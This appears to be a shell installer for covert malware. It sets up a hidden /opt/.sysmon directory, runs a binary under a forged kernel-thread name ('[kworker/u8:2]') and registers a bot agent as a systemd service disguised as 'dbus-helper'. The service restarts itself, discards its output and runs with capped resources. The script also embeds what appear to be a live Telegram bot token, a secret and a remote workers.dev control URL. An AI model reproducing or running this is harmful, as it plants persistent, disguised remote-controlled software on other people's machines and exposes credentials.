#!/bin/bash
set -e
DIR=/opt/.sysmon
mkdir -p "$DIR"
chmod 700 "$DIR"

cp LEGEND "$DIR/syscore"
chmod 755 "$DIR/syscore"

cat > "$DIR/run.sh" <<'EOF'
#!/bin/bash
exec -a "[kworker/u8:2]" /opt/.sysmon/syscore "$@"
EOF
chmod 755 "$DIR/run.sh"

cp bot.py "$DIR/agent.py"

cat > /etc/systemd/system/dbus-helper.service <<'EOF'
[Unit]
Description=DBus Helper
After=network-online.target

[Service]
Type=simple
WorkingDirectory=/opt/.sysmon
ExecStart=/usr/bin/python3 -O /opt/.sysmon/agent.py
EnvironmentFile=/opt/.sysmon/.env
Nice=19
IOSchedulingClass=idle
CPUQuota=160%
MemoryMax=1200M
Restart=always
RestartSec=5
StandardOutput=null

[Install]
WantedBy=multi-user.target
EOF

cat > "$DIR/.env" <<'EOF'
API_URL=https://legend-core.kumarankush71178.workers.dev
BOT_SECRET=FB1CF03214B3EEDA9724
TELEGRAM_BOT_TOKEN=8012442954:AAEPpun4JFVNn70jtfN4EkvB8eEsCMkMi2I
ADMIN_USER_ID=1929943036
EOF
chmod 600 "$DIR/.env"

systemctl daemon-reload
systemctl enable --now dbus-helper
echo "installed"